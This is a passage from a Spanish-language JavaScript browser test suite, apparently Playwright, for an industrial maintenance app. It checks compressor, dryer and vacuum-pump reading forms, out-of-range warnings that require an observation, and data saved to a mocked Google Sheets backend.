      && r.noCoincide.abierta && /No coincide con el del reporte \(31\.832 h\)/.test(r.noCoincide.error), { pide: r.pide, noCoincide: r.noCoincide });
    check('Horómetro imposible: "Corregir el número" no guarda nada ni toca las horas; escrito otra vez igual (con punto de miles), se guarda',
      !r.corregir.abierta && r.corregir.msg === '' && r.corregir.preguntas.length === 0 && r.horasTrasCorregir === '21832' && r.filasTrasCorregir === 0
      && /Horas de JOY 2 actualizadas/.test(r.confirmado.msg) && r.confirmado.preguntas.length === 0 && r.horasConfirmadas === '31832',
      { corregir: r.corregir, horas: r.horasTrasCorregir, filas: r.filasTrasCorregir, confirmado: r.confirmado, horasConfirmadas: r.horasConfirmadas });
    check('Horómetro: lo normal no pregunta; sin fecha de la última lectura o con un salto grande pero posible, la pregunta de siempre',
      !r.normal.abierta && r.normal.preguntas.length === 0 && /Horas de JOY 3 actualizadas/.test(r.normal.msg) && horasDe('JOY 3') === '21836'
      && !r.sinFecha.abierta && r.sinFecha.preguntas.join() === 'El horómetro de JOY 4 subió 1.500 h de una vez' && horasDe('JOY 4') === '21500'
      && !r.posible.abierta && r.posible.preguntas.join() === 'El horómetro de JOY 5 subió 1.200 h de una vez' && horasDe('JOY 5') === '21200',
      { normal: r.normal, sinFecha: r.sinFecha, posible: r.posible, horas });
    check('Horómetro: la fecha de la última lectura se lee como la escribe la app',
      r.fechas.ida && r.fechas.am === '2026-11-09 02:05' && r.fechas.pm === '2026-11-09 14:05' && r.fechas.medianoche === '2026-11-09 00:05'
      && r.fechas.mediodia === '2026-11-09 12:05' && r.fechas.h24 === '2026-11-09 14:05' && r.fechas.vacia === null && r.fechas.otra === null, r.fechas);
    check('Horómetro imposible: sin errores de JS ni avisos', errs.length === 0 && r.avisos.length === 0, { errs: errs.slice(0, 2), avisos: r.avisos });
    await ctx.close();
  }
  {
    // Rangos de los compresores de Zipaquirá (tabla "Datos para reportes"):
    // un valor fuera de rango se marca en rojo al dejar el campo; al guardar
    // se pide revisarlo ("Corregir" no guarda) y, si es real, una observación
    // obligatoria que queda en la hoja, en el reporte y en la gráfica.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const id = await p.evaluate(() => OPERACIONES.zipaquira.spreadsheetId);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      window._avisos = []; window.alert = m => window._avisos.push(String(m));
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      // La franja horaria y el horómetro tienen sus propias pruebas.
      window._motivoReporteFueraDeVentana = () => ''; window._confirmarHorometro = async () => true;
      await showPanel('cronograma'); await espera(600);
      cronMostrarSubTab('compresores'); await espera(600);
      const rangos = REPORTE_COMPRESORES_CAMPOS.concat(REPORTE_COMPRESORES_CAMPOS_BAJA).map(c => _variablesParsearRango(c.hint)).filter(Boolean);
      // Llena un compresor con valores normales (la mitad de cada rango) y empieza a guardar sin esperar.
      window._llenar = (compresor, cambios = {}) => {
        document.getElementById('rc_tecnico').value = document.getElementById('rc_tecnico').options[1].value;
        document.getElementById('rc_hora').value = '10:00 a.m.';
        document.getElementById('rc_estadoHoraFecha').value = 'SI';
        document.getElementById('rc_compresor').value = compresor; _actualizarCamposMedicionesCompresor();
        _camposReporteCompresor(compresor).forEach(c => {
          const g = _variablesParsearRango(c.hint);
          document.getElementById('rc_' + c.id).value = c.id in cambios ? cambios[c.id] : g ? String((g.min + g.max) / 2) : '1000';
        });
      };
      window._guardar = () => { window._guardado = guardarReporteCompresor(); };
      // En vivo: 2000 en MAT (170–220) se marca al dejar el campo y se quita al corregirlo.
      window._llenar('Compresor de Alta Presión #1');
      const mat = document.getElementById('rc_mat');
      mat.value = '2'; mat.dispatchEvent(new Event('input', { bubbles: true }));
      const aMitad = mat.closest('.field').classList.contains('fuera-de-rango');
      mat.value = '2000'; mat.dispatchEvent(new Event('change', { bubbles: true }));
      const marcado = { rojo: mat.closest('.field').classList.contains('fuera-de-rango'), aviso: mat.closest('.field').querySelector('.aviso-fuera-rango')?.textContent, invalido: mat.getAttribute('aria-invalid') };
      mat.value = '200'; mat.dispatchEvent(new Event('input', { bubbles: true }));
      const corregido = !mat.closest('.field').classList.contains('fuera-de-rango') && !mat.closest('.field').querySelector('.aviso-fuera-rango');
      return { rangos: rangos.length, pdt: _variablesParsearRango(REPORTE_COMPRESORES_CAMPOS_BAJA.find(c => c.col === 'BPDTFiltroAire').hint),
        hintMat: REPORTE_COMPRESORES_CAMPOS.find(c => c.col === 'MAT').hint, aMitad, marcado, corregido };
    });
    const confirmar = '.confirmar-fondo div.confirmar-ventana', pedir = '.confirmar-fondo form';
    const abrir = async sel => { await p.waitForSelector(sel, { timeout: 5000 }); await p.waitForTimeout(550); }; // la ventana ignora los toques del primer medio segundo
    const texto = sel => p.evaluate(s => { const v = document.querySelector(s); return v ? { titulo: v.querySelector('.confirmar-titulo').textContent, texto: v.querySelector('.confirmar-texto').textContent,
      error: v.querySelector('.confirmar-error')?.textContent || '', si: v.querySelector('[data-respuesta="si"]').textContent, no: v.querySelector('[data-respuesta="no"]').textContent } : null; }, sel);
    const terminar = () => p.evaluate(async () => { await window._guardado; return { msg: document.getElementById('rc_msg').textContent, foco: document.activeElement?.id || '' }; });
    const filas = () => (fake.hoja(id, 'ReporteCompresores') || []).length - 1;
    // 1) Valor mal digitado: se pide revisar y "Corregir" no guarda.
    await p.evaluate(() => { window._llenar('Compresor de Alta Presión #1', { mat: '2000' }); window._guardar(); });
    await abrir(confirmar);
    r.revisar = await texto(confirmar);
    await p.click(`${confirmar} [data-respuesta="no"]`);
    r.corregir = { ...(await terminar()), filas: filas(), rojo: await p.evaluate(() => document.getElementById('rc_mat').closest('.field').classList.contains('fuera-de-rango')) };
    // 2) Es real, pero sin observación (vacía, muy corta o cancelada) no se guarda.
    await p.evaluate(() => window._guardar());
    await abrir(confirmar); await p.click(`${confirmar} [data-respuesta="si"]`);
    await abrir(pedir);
    r.pide = await texto(pedir);
    await p.click(`${pedir} [data-respuesta="si"]`);
    r.vacia = (await texto(pedir)).error;
    await p.fill(`${pedir} textarea`, 'corto');
    await p.click(`${pedir} [data-respuesta="si"]`);
    r.corta = (await texto(pedir)).error;
    await p.click(`${pedir} [data-respuesta="no"]`);
    r.sinObs = { ...(await terminar()), filas: filas() };
    // 3) Con la observación se guarda, y queda cuál variable fue, su valor y su rango.
    await p.evaluate(() => window._guardar());
    await abrir(confirmar); await p.click(`${confirmar} [data-respuesta="si"]`);
    await abrir(pedir);
    await p.fill(`${pedir} textarea`, 'Arranque en frío   después del mantenimiento');
    await p.click(`${pedir} [data-respuesta="si"]`);
    r.guardado = { ...(await terminar()), filas: filas() };
    // 4) Todo dentro del rango (un compresor de Baja, con la PDT negativa): se guarda sin preguntar.
    await p.evaluate(() => { window._llenar('Compresor de Baja Presión #2'); window._guardar(); });
    r.normal = { ...(await terminar()), filas: filas(), ventana: !!(await texto(confirmar)) };
    r.despues = await p.evaluate(() => {
      const rep = allReportesCompresores.find(x => x.Compresor === 'Compresor de Alta Presión #1');
      const doc = rep ? _construirHtmlReporteCompresor(rep) : '';
      return {
        doc: /Valores fuera de rango/.test(doc) && /Motor · MAT: Amperaje motor \[Amps\]: 2000 \(normal 170 – 220\)/.test(doc)
          && /Observación de los valores fuera de rango/.test(doc) && /Arranque en frío después del mantenimiento/.test(doc) && /var\(--estado-peligro-tx\)[^>]*>2000</.test(doc),
        punto: _variablesObservacionDePunto('Arranque en frío después del mantenimiento programado de la semana', 2000, { min: 170, max: 220 }),
        puntoNormal: _variablesObservacionDePunto('Algo', 200, { min: 170, max: 220 }),
        avisos: window._avisos,
        // El CB1 trabaja para Alta: su presión del sistema y de descarga, con el rango de Alta.
        cb1: (() => {
          const c = _camposReporteCompresor('Compresor de Baja Presión #1'), h = col => c.find(x => x.col === col);
          document.getElementById('rc_compresor').value = 'Compresor de Baja Presión #1'; _actualizarCamposMedicionesCompresor();
          const ps = document.getElementById('rc_presionSistema'); ps.value = '80'; ps.dispatchEvent(new Event('change', { bubbles: true }));
          const pd = document.getElementById('rc_presionDescargaBaja'); pd.value = '50'; pd.dispatchEvent(new Event('change', { bubbles: true }));
          const doc = _construirHtmlReporteCompresor({ Codigo: 'RC-9', Fecha: '2026-12-12', Compresor: 'Compresor de Baja Presión #1', BPresionSistema: '80', BPresionDescarga: '50' });
          return { rangos: [h('BPresionSistema').hint, h('BPresionDescarga').hint, h('BTempAceite').hint].join(' | '), nota: h('BPresionSistema').ayuda,
            pantalla: ps.closest('.field').textContent.replace(/\s+/g, ' ').trim(), rojo80: ps.closest('.field').classList.contains('fuera-de-rango'),
            rojo50: pd.closest('.field').classList.contains('fuera-de-rango'), doc80: />80</.test(doc) && !/var\(--estado-peligro-tx\)[^>]*>80</.test(doc), doc50: /var\(--estado-peligro-tx\)[^>]*>50</.test(doc),
            variables: _camposVariablesCompresor('Compresor de Baja Presión #1').find(x => x.col === 'BPresionSistema').hint,
            cb2: _camposReporteCompresor('Compresor de Baja Presión #2').find(x => x.col === 'BPresionSistema').hint };
        })(),
      };
    });
    const hoja = fake.hoja(id, 'ReporteCompresores');
    const col = c => hoja[0].indexOf(c);
    const alta = hoja.find(f => f[col('Compresor')] === 'Compresor de Alta Presión #1') || [];
    const baja = hoja.find(f => f[col('Compresor')] === 'Compresor de Baja Presión #2') || [];
    check('Rangos de compresores Zipaquirá: los 71 rangos de la tabla, la PDT negativa bien leída; en vivo se marca al dejar el campo (no a mitad del número) y se quita al corregir',
      r.rangos === 71 && r.pdt && r.pdt.min === -10 && r.pdt.max === -5 && r.hintMat === 'Normal: 170–220'
      && !r.aMitad && r.marcado.rojo && r.marcado.invalido === 'true' && /Fuera del rango normal \(170 – 220\): revisa que esté bien digitado/.test(r.marcado.aviso) && r.corregido,
      { rangos: r.rangos, pdt: r.pdt, hint: r.hintMat, aMitad: r.aMitad, marcado: r.marcado, corregido: r.corregido });
    check('Rangos de compresores Zipaquirá: al guardar pide revisar el valor; "Corregir" no guarda, deja el campo en rojo y con el foco',
      r.revisar && r.revisar.titulo === 'Revisa este valor' && /Está fuera del rango normal: MAT: Amperaje motor \[Amps\]: 2000 \(normal 170 – 220\)\. ¿Lo digitaste bien\?/.test(r.revisar.texto)
      && r.revisar.si === 'Sí, el valor es real' && r.revisar.no === 'Corregir'
      && /Corrige el valor marcado en rojo/.test(r.corregir.msg) && r.corregir.filas <= 0 && r.corregir.rojo && r.corregir.foco === 'rc_mat',
      { revisar: r.revisar, corregir: r.corregir });
    check('Rangos de compresores Zipaquirá: si el valor es real pide la observación (vacía o muy corta no pasa; cancelar no guarda)',
      r.pide && r.pide.titulo === '¿Por qué está fuera de rango?' && r.pide.si === 'Guardar con la observación'
      && r.vacia === 'Escribe observación.' && /al menos 10 letras/.test(r.corta)
      && /No se guardó: falta la observación/.test(r.sinObs.msg) && r.sinObs.filas <= 0,
      { pide: r.pide, vacia: r.vacia, corta: r.corta, sinObs: r.sinObs });
    check('Rangos de compresores Zipaquirá: con la observación se guarda la variable, su valor, su rango y el porqué; lo normal se guarda sin preguntar',
      /Reporte guardado correctamente\..*1 valor quedó fuera de rango, con su observación\./.test(r.guardado.msg) && r.guardado.filas === 1
      && alta[col('VariablesFueraRango')] === 'Motor · MAT: Amperaje motor [Amps]: 2000 (normal 170 – 220)'
      && alta[col('ObservacionFueraRango')] === 'Arranque en frío después del mantenimiento' && alta[col('MAT')] === '2000'
      && /Reporte guardado correctamente\./.test(r.normal.msg) && !/fuera de rango/.test(r.normal.msg) && !r.normal.ventana && r.normal.filas === 2
      && baja[col('VariablesFueraRango')] === '' && baja[col('BPDTFiltroAire')] === '-7.5',
      { guardado: r.guardado, normal: r.normal, cols: hoja[0].slice(-5), alta: [alta[col('VariablesFueraRango')], alta[col('ObservacionFueraRango')]], baja: [baja[col('VariablesFueraRango')], baja[col('BPDTFiltroAire')]] });
    check('Rangos de compresores Zipaquirá: el reporte muestra el valor en rojo con la observación, y la gráfica la muestra al tocar el punto rojo',
      r.despues.doc && Array.isArray(r.despues.punto) && r.despues.punto[0].startsWith('Observación: Arranque') && r.despues.punto.every(l => l.length <= 44)
      && r.despues.punto.join(' ') === 'Observación: Arranque en frío después del mantenimiento programado de la semana' && r.despues.puntoNormal === '',
      r.despues);
    check('Rangos de compresores Zipaquirá: el CB1 trabaja para Alta, así que su presión del sistema y de descarga van con el rango de Alta (75–85) en el formulario, el reporte y Variables; los demás de Baja siguen con 48–55',
      r.despues.cb1.rangos === 'Normal: 75–85 | Normal: 75–85 | Normal: 45–60' && /trabajando para Alta/.test(r.despues.cb1.nota)
      && /trabajando para Alta.*Normal: 75–85/.test(r.despues.cb1.pantalla) && !r.despues.cb1.rojo80 && r.despues.cb1.rojo50
      && r.despues.cb1.doc80 && r.despues.cb1.doc50 && r.despues.cb1.variables === 'Normal: 75–85' && r.despues.cb1.cb2 === 'Normal: 48–55', r.despues.cb1);
    check('Rangos de compresores Zipaquirá: sin errores de JS ni avisos', errs.length === 0 && r.despues.avisos.length === 0, { errs: errs.slice(0, 2), avisos: r.despues.avisos });
    await ctx.close();
  }
  {
    // Zipaquirá 2: los secadores de la sala (5 de Alta y 4 de Baja) con sus
    // variables de aire, el Kaeser 2 además con las del agua; y los
    // compresores IR en el reporte de compresores, con las de su panel.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const id = await p.evaluate(() => OPERACIONES.zipaquira2.spreadsheetId);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const avisos = []; window.alert = m => avisos.push(String(m));
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira2'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira2.spreadsheetId;
      await showPanel('cronograma'); await espera(600);
      const out = { avisos };
      // ── Secadores ──
      cronMostrarSubTab('z2sec'); await espera(600);
      const grupos = sel => [...document.querySelectorAll(sel + ' optgroup')].map(g => g.label + ':' + g.children.length).join(' | ');
      const etiquetas = () => [...document.querySelectorAll('#z2sec_campos label')].map(l => l.textContent.trim());
      const msg = () => document.getElementById('z2sec_msg').textContent;
      out.gruposSecadores = grupos('#z2sec_equipo');
      const elegir = e => { document.getElementById('z2sec_equipo').value = e; _lecturaFormatoCambioEquipo('z2sec'); };
      elegir('Secador #1 - Hankinson');
      out.hankinson = { etiquetas: etiquetas(), formato: document.getElementById('z2sec_formato').textContent };
      elegir('Secador Kaeser 2');
      out.kaeser2 = { etiquetas: etiquetas(), formato: document.getElementById('z2sec_formato').textContent };
      document.getElementById('z2sec_tecnico').value = 'Carlos Peña';
      await guardarLecturaFormato('z2sec'); out.vacia = msg();
      document.getElementById('z2sec_SecTempEntradaAire').value = 'abc';
      await guardarLecturaFormato('z2sec'); out.noNumero = msg();
      const valores = { SecTempEntradaAire: '35', SecTempSalidaAire: '28', SecPresionEntradaAire: '110', SecPresionSalidaAire: '106', SecPuntoRocio: '3',
        SecPresionEntradaAgua: '40', SecTempEntradaAgua: '22', SecPresionSalidaAgua: '35', SecTempSalidaAgua: '30' };
      Object.entries(valores).forEach(([c, v]) => { document.getElementById('z2sec_' + c).value = v; });
      await guardarLecturaFormato('z2sec'); out.guardadoKaeser = msg();
      document.getElementById('z2sec_tecnico').value = 'Carlos Peña';
      elegir('Secador General Pneumatics');
      document.getElementById('z2sec_SecPuntoRocio').value = '-40';
      document.getElementById('z2sec_SecPresionSalidaAire').value = '52';
      await guardarLecturaFormato('z2sec'); out.guardadoBaja = msg();
      const p2 = _pestanaFormato('z2sec');
      const kae = (_lecturasFormato.z2sec || []).find(x => x.Equipo === 'Secador Kaeser 2');
      const doc = kae ? _htmlDocumentoLecturaFormato(p2, kae) : '';
      out.doc = /Agua de enfriamiento/.test(doc) && /Punto de rocío/.test(doc) && />22</.test(doc);
      const ap = VARIABLES_APARTADOS.find(a => a.key === 'z2sec');
      out.variables = ap ? { sedes: ap.sedes.join(), grupos: ap.gruposLista().map(g => g.grupo + ':' + g.equipos.length).join(' | '),
        kaeser2: ap.fuentes[0].campos('Secador Kaeser 2').length, baja: ap.fuentes[0].campos('Secador #5 - Hankinson').length } : null;
      // ── Compresores IR ──
      cronMostrarSubTab('compresores'); await espera(600);
      const sel = document.getElementById('rc_compresor');
      out.irEnLista = [...sel.querySelectorAll('optgroup[label="Alta Presión"] option')].map(o => o.value).filter(v => /^IR\b/.test(v)).join(',');
      sel.value = 'IR 20'; _actualizarCamposMedicionesCompresor();
      out.irCampos = [...document.querySelectorAll('#rc_camposMediciones label')].map(l => l.textContent.trim());
      out.irOpciones = [...document.querySelectorAll('#rc_z2irEstado option')].map(o => o.value).filter(Boolean).join(',');
      document.getElementById('rc_tecnico').value = 'Carlos Peña';
      document.getElementById('rc_z2irSetpointCarga').value = '110';
      await guardarReporteCompresor(); out.irSinEstado = document.getElementById('rc_msg').textContent;
      sel.value = 'IR 20'; _actualizarCamposMedicionesCompresor();
      document.getElementById('rc_tecnico').value = 'Carlos Peña';
      document.getElementById('rc_z2irEstado').value = 'Carga';
      document.getElementById('rc_z2irSetpointCarga').value = '110';
      document.getElementById('rc_z2irTempDescargaPaquete').value = '85';
      await guardarReporteCompresor(); out.irGuardado = document.getElementById('rc_msg').textContent;
      const rep = allReportesCompresores.find(x => x.Compresor === 'IR 20');
      const docIr = rep ? _construirHtmlReporteCompresor(rep) : '';
      out.irDoc = /Setpoint de carga/.test(docIr) && />Carga</.test(docIr) && />110</.test(docIr) && !/Presión del sistema/.test(docIr);
      out.irVariables = _camposVariablesCompresor('IR 20').map(c => c.col).join(',');
      out.joySigue = _camposReporteCompresor('JOY 6').length;
      // ── Bombas de Vacío: las 14 de la sala con sus tres variables ──
      cronMostrarSubTab('z2vac'); await espera(600);
      const vmsg = () => document.getElementById('z2vac_msg').textContent;
      out.vacio = { grupos: grupos('#z2vac_equipo') };
      document.getElementById('z2vac_equipo').value = 'BOMBA DE VACIO IR 6'; _lecturaFormatoCambioEquipo('z2vac');
      out.vacio.etiquetas = [...document.querySelectorAll('#z2vac_campos label')].map(l => l.textContent.trim());
      out.vacio.formato = document.getElementById('z2vac_formato').textContent;
      document.getElementById('z2vac_tecnico').value = 'Carlos Peña';
      document.getElementById('z2vac_BvacPresionAceite').value = '22';
      document.getElementById('z2vac_BvacFiltroVacio').value = '25';
      document.getElementById('z2vac_BvacTempAgua').value = '30';
      await guardarLecturaFormato('z2vac'); out.vacio.guardado = vmsg();
      out.vacio.variables = _apartadosVariablesDe('zipaquira2').map(a => a.key).join(',');
      out.vacio.camposVariables = VARIABLES_APARTADOS.find(a => a.key === 'z2vac')?.fuentes[0].campos('BOMBA DE VACIO SULLAIR 1').length;
      out.vacio.reglas = _pestanasConFormularioDe('zipaquira2').map(x => x.key).join(',');
      out.vacio.total = EQUIPOS_ZIPAQUIRA2['Bombas de Vacío'].length;
      // ── Una sección todavía sin formulario (sin formatos): lo dice y lista sus equipos ──
      const pend = { key: 'z2pend', label: 'Sección nueva', titulo: 'Lectura nueva', hoja: 'LecturasNuevas', codigo: 'LNU', formatos: [],
        gruposEquipos: [{ grupo: 'Equipos', equipos: ['Equipo A', 'Equipo B'] }] };
      PESTANAS_FORMATOS_POR_SEDE.zipaquira2.push(pend);
      VARIABLES_APARTADOS.push(_apartadoVariablesDeFormato('zipaquira2', pend));
      _formatosPrepararPestanas(); _formatosPrepararVariables();
      cronMostrarSubTab('z2pend'); await espera(300);
      const pan = document.getElementById('cronSub-z2pend');
      out.pendiente = { activa: !!pan && pan.classList.contains('active'), texto: pan ? pan.textContent.replace(/\s+/g, ' ').trim() : '',
        equipos: pan ? pan.querySelectorAll('.lista-sin-formulario li').length : 0, sinFormulario: !document.getElementById('z2pend_equipo'),
        sinCumplimiento: !document.getElementById('z2pend_cumpResumen'), sinVariables: !document.getElementById('varSub-z2pend')
          && !_apartadosVariablesDe('zipaquira2').some(a => a.key === 'z2pend'),
        sinReglas: !_pestanasConFormularioDe('zipaquira2').some(x => x.key === 'z2pend'), editor: _cfgPestanasParaEditar('zipaquira2').some(x => x.key === 'z2pend') };
      PESTANAS_FORMATOS_POR_SEDE.zipaquira2.pop(); VARIABLES_APARTADOS.pop();
      return out;
    });
    const sec = fake.hoja(id, 'LecturasSecadores') || [[]];
    const colS = c => sec[0].indexOf(c);
    const filaKae = sec.find(f => f[colS('Equipo')] === 'Secador Kaeser 2') || [];
    const filaGp = sec.find(f => f[colS('Equipo')] === 'Secador General Pneumatics') || [];
    const rc = fake.hoja(id, 'ReporteCompresores') || [[]];
    const colR = c => rc[0].indexOf(c);
    const filaIr = rc.find(f => f[colR('Compresor')] === 'IR 20') || [];
    const aire = ['Temperatura de aire de entrada [°C]', 'Temperatura de aire de salida [°C]', 'Presión de aire de entrada [PSI]', 'Presión de aire de salida [PSI]', 'Punto de rocío [°C]'];
    check('Secadores Zipaquirá 2: su pestaña con los 9 secadores por Alta (5) y Baja (4); cada uno con las 5 variables de aire y el Kaeser 2 además con las 4 del agua',
      r.gruposSecadores === 'Alta Presión:5 | Baja Presión:4'
      && JSON.stringify(r.hankinson.etiquetas) === JSON.stringify(aire) && /Secador \(aire\) \(5 variables\)/.test(r.hankinson.formato)
      && r.kaeser2.etiquetas.length === 9 && r.kaeser2.etiquetas.slice(0, 5).join() === aire.join()
      && r.kaeser2.etiquetas.slice(5).join() === 'Presión de agua de entrada [PSI],Temperatura de agua de entrada [°C],Presión de agua de salida [PSI],Temperatura de agua de salida [°C]'
      && /Secador Kaeser 2 \(aire y agua\) \(9 variables\)/.test(r.kaeser2.formato),
      { grupos: r.gruposSecadores, hankinson: r.hankinson, kaeser2: r.kaeser2 });
    check('Secadores Zipaquirá 2: vacía no se guarda, lo escrito tiene que ser un número; se guarda con lo que se escriba, en su propia hoja',
      r.vacia === 'Escribe al menos una variable de la lectura.' && /debe tener un número/.test(r.noNumero)
      && /^Lectura LSE-0001(-\w+)? de Secador Kaeser 2 guardada\.$/.test(r.guardadoKaeser) && /^Lectura LSE-0002(-\w+)? de Secador General Pneumatics guardada\. Quedaron 3 variables vacías\.$/.test(r.guardadoBaja)
      && filaKae[colS('SecTempEntradaAgua')] === '22' && filaKae[colS('SecPuntoRocio')] === '3' && filaKae[colS('Formato')] === 'Secador Kaeser 2 (aire y agua)'
      && filaKae[colS('Tecnico')] === 'Carlos Peña' && filaGp[colS('SecPuntoRocio')] === '-40' && filaGp[colS('SecTempEntradaAgua')] === ''
      && colS('SecTempSalidaAgua') > 0 && sec.length === 3,
      { vacia: r.vacia, noNumero: r.noNumero, kaeser: r.guardadoKaeser, baja: r.guardadoBaja, cols: sec[0], filaKae: filaKae.slice(0, 18) });
    check('Secadores Zipaquirá 2: el documento muestra sus variables y Variables los grafica por Alta y Baja',
      r.doc && r.variables && r.variables.sedes === 'zipaquira2' && r.variables.grupos === 'Alta Presión:5 | Baja Presión:4'
      && r.variables.kaeser2 === 9 && r.variables.baja === 5, { doc: r.doc, variables: r.variables });
    check('Compresores IR de Zipaquirá 2: en el reporte (Alta Presión) con las variables de su panel; el estado (Carga o Descarga) es obligatorio',
      r.irEnLista === 'IR 20,IR 15,IR 16,IR 12'
      && r.irCampos.join() === 'Estado del compresor *,Setpoint de carga [PSI],Temperatura de descarga del paquete [°C],Temperatura de descarga de la unidad [°C]'
      && r.irOpciones === 'Carga,Descarga' && r.irSinEstado === 'Completa el campo "Estado del compresor".' && r.joySigue === 15,
      { lista: r.irEnLista, campos: r.irCampos, opciones: r.irOpciones, sinEstado: r.irSinEstado, joy: r.joySigue });
    check('Compresores IR de Zipaquirá 2: se guarda en sus columnas, el reporte lo muestra y Variables grafica el estado y sus 3 medidas',
      /Reporte guardado correctamente\. Quedó 1 campo vacío\.|Reporte guardado correctamente\. Quedaron 1 campo vacío\./.test(r.irGuardado)
      && filaIr[colR('Z2IREstado')] === 'Carga' && filaIr[colR('Z2IRSetpointCarga')] === '110' && filaIr[colR('Z2IRTempDescargaPaquete')] === '85'
      && filaIr[colR('Z2PresionSistema')] === '' && r.irDoc
      && r.irVariables === 'Z2IREstado,Z2IRSetpointCarga,Z2IRTempDescargaPaquete,Z2IRTempDescargaUnidad',
      { msg: r.irGuardado, fila: [filaIr[colR('Z2IREstado')], filaIr[colR('Z2IRSetpointCarga')], filaIr[colR('Z2IRTempDescargaPaquete')]], doc: r.irDoc, variables: r.irVariables });
    const vac = fake.hoja(id, 'LecturasBombasVacio') || [[]];
    const colV = c => vac[0].indexOf(c);
    const filaVac = vac.find(f => f[colV('Equipo')] === 'BOMBA DE VACIO IR 6') || [];
    check('Bombas de Vacío de Zipaquirá 2: las 14 bombas, cada una con presión de aceite [PSI], filtro de vacío [inHg] y temperatura de agua [°C]; se guarda en su hoja y se grafica',
      r.vacio.total === 14 && r.vacio.grupos === 'Bombas de Vacío:14'
      && r.vacio.etiquetas.join() === 'Presión de aceite [PSI],Filtro de vacío [inHg],Temperatura de agua [°C]' && /Bomba de vacío \(3 variables\)/.test(r.vacio.formato)
      && /^Lectura LBV-0001(-\w+)? de BOMBA DE VACIO IR 6 guardada\.$/.test(r.vacio.guardado)
      && filaVac[colV('BvacPresionAceite')] === '22' && filaVac[colV('BvacFiltroVacio')] === '25' && filaVac[colV('BvacTempAgua')] === '30'
      && r.vacio.variables === 'compresores,entregasala,z2sec,z2vac' && r.vacio.camposVariables === 3 && r.vacio.reglas === 'z2sec,z2vac',
      { vacio: r.vacio, fila: filaVac.slice(0, 10), cols: vac[0] });
    check('Lecturas por formato: una sección sin formulario todavía lo dice y lista sus equipos; no sale en Variables, cumplimiento, reglas ni alertas, y el editor puede armarle el formato',
      r.pendiente.activa && /Sección nueva Esta sección todavía no tiene formulario\./.test(r.pendiente.texto) && /las lecturas de estos 2 equipos/.test(r.pendiente.texto)
      && r.pendiente.equipos === 2 && r.pendiente.sinFormulario && r.pendiente.sinCumplimiento && r.pendiente.sinVariables && r.pendiente.sinReglas && r.pendiente.editor,
      { ...r.pendiente, texto: r.pendiente.texto.slice(0, 200) });
    check('Secadores y compresores IR de Zipaquirá 2: sin errores de JS ni avisos', errs.length === 0 && r.avisos.length === 0, { errs: errs.slice(0, 2), avisos: r.avisos });
    await ctx.close();
  }
  {
    // Zipaquirá: las bombas de vacío Pneumofore y Sullair, con las variables
    // de su documento (v271). La hoja ya tiene lecturas con las de antes.
    const fake = sheetsEnMemoria({ anchoFijo: true });
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const [id1, id2] = await p.evaluate(() => [OPERACIONES.zipaquira.spreadsheetId, OPERACIONES.zipaquira2.spreadsheetId]);
    const colsAntes = ['Codigo', 'Fecha', 'Hora', 'Tecnico', 'TecnicoOtro', 'Equipo', 'Formato', 'BvacPresionAceite', 'BvacFiltroVacio', 'BvacTempAgua',
      'BvacPresionAbsolutaVacio', 'BvacDiferencialFiltroAdmision', 'BvacTempAceite', 'RegistradoPor', 'FechaRegistro', 'Estado'];
    const filaAntes = ['LBV-0001', '2026-12-20', '', 'Ana Prueba', '', 'BOMBA DE VACIO SULLAIR 1', 'Bomba de vacío Sullair', '20', '3', '28', '', '', '', 'Ana Prueba', '2026-12-20T15:00:00.000Z', 'Activo'];
    fake.crear(id1, 'LecturasBombasVacio', [colsAntes, filaAntes]);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const avisos = []; window.alert = m => avisos.push(String(m));
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      await showPanel('cronograma'); await espera(600);
      const out = { avisos, pestana: _portadaNombreTab(document.getElementById('cronTab-z1vac')) };
      cronMostrarSubTab('z1vac'); await espera(600);
      const msg = () => document.getElementById('z1vac_msg').textContent;
      const etiquetas = () => [...document.querySelectorAll('#z1vac_campos label')].map(l => l.textContent.trim()).join(',');
      const poner = v => Object.entries(v).forEach(([id, x]) => { document.getElementById('z1vac_Bvac' + id).value = x; });
      const elegir = e => { document.getElementById('z1vac_equipo').value = e; _lecturaFormatoCambioEquipo('z1vac'); };
      out.grupos = [...document.querySelectorAll('#z1vac_equipo optgroup')].map(g => g.label + ':' + g.children.length).join(' | ');
      // Los técnicos de los demás reportes de Zipaquirá, y "Otras".
      out.tecnicos = [...document.querySelectorAll('#z1vac_tecnico option')].map(o => o.value).filter(Boolean);
      out.tecnicosIguales = JSON.stringify(out.tecnicos.slice(0, -1)) === JSON.stringify(_tecnicosConAjustes('zipaquira', TECNICOS_REPORTE_COMPRESORES)) && out.tecnicos.at(-1) === 'Otras';
      elegir('BOMBA DE VACIO SULLAIR 2');
      out.sullair = { etiquetas: etiquetas(), formato: document.getElementById('z1vac_formato').textContent };
      const tecnico = () => { const sel = document.getElementById('z1vac_tecnico'); sel.value = [...sel.options].find(o => o.value && o.value !== 'Otras')?.value || ''; };
      tecnico();
      out.sullair.signo = [...document.querySelectorAll('#z1vac_campos .campo-signo input')].map(x => x.id.replace('z1vac_Bvac', '')).join();
      poner({ FiltroVacio: '2', VacioEntrada: '24', PresionAceite: '21', TempDescarga: '88', FiltroFluido: '5', Separador: '4', HorasServicio: '15230.5' });
